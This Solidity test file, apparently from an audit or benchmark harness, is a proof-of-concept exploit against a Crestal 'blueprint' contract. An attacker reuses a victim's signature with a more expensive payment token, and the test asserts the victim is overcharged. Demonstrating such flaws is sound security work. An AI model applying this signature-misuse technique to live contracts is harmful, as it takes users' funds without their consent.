// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_225_L01_r1 is ExhibitHarness {
    MockERC20 private highToken;
    MockERC20 private lowToken;
    address private victim;
    address private attacker;
    uint256 private constant PK = 0xA11CE;

    function _setupPaymentTokens() private {
        highToken = new MockERC20();
        lowToken = new MockERC20();

        blueprint.addPaymentAddress(address(lowToken));
        blueprint.addPaymentAddress(address(highToken));
        blueprint.setCreateAgentTokenCost(address(lowToken), 100e18);
        blueprint.setCreateAgentTokenCost(address(highToken), 1000e18);

        highToken.mint(victim, 1000e18);
        lowToken.mint(victim, 100e18);

        vm.startPrank(victim);
        highToken.approve(address(blueprint), type(uint256).max);
        lowToken.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();
    }

    function _register() private {
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(highToken));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);
        _impact("cond_front_run", 1);
        _impact("cond_admin_action", 1);

        victim = vm.addr(PK);
        attacker = address(0xB0B);

        _setupPaymentTokens();
        _register();

        bytes32 pid = keccak256("exploit-project");
        string memory prop = "base64Proposal";
        string memory url = "app.crestal.network";

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 beforeBal = highToken.balanceOf(victim);

        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(pid, prop, address(0), url, address(highToken), sig);

        assertEq(highToken.balanceOf(victim), beforeBal - 1000e18, "victim did not pay high cost");
        assertEq(
            highToken.balanceOf(blueprint.feeCollectionWalletAddress()),
            1000e18,
            "fee wallet did not receive"
        );
    }
}
